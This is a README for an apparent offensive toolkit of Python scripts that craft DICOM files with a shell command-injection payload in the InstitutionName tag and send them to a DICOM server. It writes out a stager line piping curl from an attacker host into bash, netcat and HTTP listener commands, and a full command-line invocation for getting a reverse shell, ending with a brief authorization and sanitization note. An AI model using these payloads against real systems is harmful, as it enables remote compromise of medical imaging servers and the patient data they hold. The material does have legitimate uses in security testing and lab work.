# DICOM Dataset Creator & Stager Scripts

This repository contains three Python scripts for generating synthetic DICOM (`.dcm`) datasets and testing DICOM C-STORE tag command-injection workflows in authorized lab environments:

* `basic_dicom_creator.py`: Builds a valid Secondary Capture `.dcm` file with a synthetic `16x16` pixel buffer (`MONOCHROME2`, 8-bit) and standard metadata (`PatientName`, `PatientID`, `InstitutionName`, UIDs).
* `revshell_manual_listener.py`: Generates a `.dcm` file with a command-injection payload in `InstitutionName` (`x;curl -s http://<ATTACKER_IP>:<HTTP_PORT>/<SHELL_NAME>|bash;`) and sends it via `storescu` while you run HTTP and reverse shell listeners manually in separate terminals.
* `revshell_cli_all_in_one.py`: Accepts target, AE Title, HTTP stager, reverse shell, and DICOM tag options via CLI arguments (`argparse`), writes the `.dcm` file, and sends it with `storescu`.

## Requirements

* Python 3.x with `numpy` and `pydicom` installed
* `storescu` (from DCMTK) available in `PATH` for `revshell_manual_listener.py` and `revshell_cli_all_in_one.py`

## 1. Generating a Basic `.dcm` File (`basic_dicom_creator.py`)

Creates a plain `sample.dcm` file without an injection payload:

```bash
python3 basic_dicom_creator.py

```

## 2. Manual Listener Workflow (`revshell_manual_listener.py`)

Set `<TARGET-IP>`, `<CALLED-AE>`, `<CALLING-AE>`, `<ATTACKER-IP>`, `HTTP_PORT`, and `SHELL_NAME` in `revshell_manual_listener.py`, then run listeners in separate terminals before executing the script:

**Terminal 1 — HTTP Payload Server** (host your shell script named `shell` or matching `SHELL_NAME`):

```bash
python3 -m http.server 8000

```

**Terminal 2 — Reverse Shell Listener**:

```bash
nc -lvnp 9001

```

**Terminal 3 — Generate and Send `.dcm` via `storescu**`:

```bash
python3 revshell_manual_listener.py

```

## 3. All-in-One CLI Workflow (`revshell_cli_all_in_one.py`)

Start your HTTP server and listener as needed, then pass all parameters directly from the command line:

```bash
python3 revshell_cli_all_in_one.py \
  -t <TARGET_IP> \
  --port 11112 \
  --aec <CALLED_AE> \
  --aet <CALLING_AE> \
  --lhost <ATTACKER_IP> \
  --http-port 8000 \
  --rport 9001 \
  --script-name shell \
  --tag InstitutionName \
  -o rev.dcm

```

## Defensive & Authorization Notes

* Use these scripts strictly in authorized lab or CTF environments.
* Never pass DICOM metadata values directly into shell commands (`sh`/`bash`); validate and sanitize inputs, isolate DICOM services on segmented networks, and restrict AE Title and source IP access.